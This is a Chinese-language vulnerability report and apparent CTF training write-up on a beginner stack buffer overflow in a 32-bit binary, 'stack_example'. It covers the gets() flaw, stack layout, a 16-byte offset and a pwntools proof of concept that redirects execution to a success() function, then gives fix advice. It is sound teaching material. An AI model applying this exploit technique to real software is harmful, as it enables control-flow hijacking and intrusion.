# 漏洞分析报告: stack_example

## 基本信息

| 属性 | 值 |
|------|-----|
| 文件名 | stack_example |
| 文件类型 | ELF 32-bit LSB executable, Intel i386 |
| 架构 | i386 (32-bit) |
| 编译方式 | 动态链接, 未strip |
| 源代码 | 可用 (stack_example.c) |

## 保护机制

| 保护 | 状态 | 影响 |
|------|------|------|
| Stack Canary | ❌ 关闭 | 可直接覆盖返回地址 |
| NX (Non-executable) | ✅ 开启 | 栈不可执行 |
| PIE | ❌ 关闭 | 地址固定, 可预测 |
| RELRO | Partial | GOT可写 |

## 漏洞详情

### 漏洞类型
**栈缓冲区溢出 (Stack Buffer Overflow)** - 基础类型

### 漏洞位置
```c
void vulnerable() {
  char s[12];          // 12字节缓冲区
  gets(s);             // 危险函数: 无长度限制
  puts(s);
  return;
}
```

### 触发条件
1. 程序调用 `vulnerable()` 函数
2. 用户输入超过12字节的数据
3. `gets()` 不检查边界, 继续写入栈中

### 栈布局分析
```
低地址
┌─────────────────────┐
│   char s[12]        │  ← 缓冲区 (12字节)
├─────────────────────┤
│   Saved EBP         │  ← 4字节
├─────────────────────┤
│   Return Address    │  ← 目标: 覆盖为success地址
├─────────────────────┤
│   ...               │
└─────────────────────┘
高地址
```

### 偏移量计算
- 缓冲区大小: 12 字节
- 保存的EBP: 4 字节
- **总偏移量: 16 字节** (到达返回地址)

## 利用方法

### 目标函数
```c
void success() {
    puts("You Hava already controlled it.");
}
```
地址: `0x0804843b`

### 利用步骤
1. 构造payload: 16字节填充 + success函数地址
2. 发送payload到程序
3. vulnerable()返回时跳转到success()
4. 程序输出成功消息

### Payload结构
```
[16字节 'A' 填充][4字节 success地址]
```

## PoC代码

```python
from pwn import *

p = process('./stack_example')
payload = b'A' * 16 + p32(0x0804843b)
p.sendline(payload)
p.interactive()
```

## 修复建议

1. **替换危险函数**: 使用 `fgets()` 替代 `gets()`
   ```c
   fgets(s, sizeof(s), stdin);
   ```

2. **启用栈保护**: 编译时添加 `-fstack-protector-all`

3. **输入验证**: 检查输入长度是否超过缓冲区大小

## 难度评级

**初级 (Beginner)** - 适合入门学习栈溢出原理

## 参考资料

- [CTF-Wiki: 栈溢出基础](https://ctf-wiki.org/pwn/linux/stackoverflow/stack-intro/)
- [OWASP: Buffer Overflow](https://owasp.org/www-community/vulnerabilities/Buffer_Overflow)
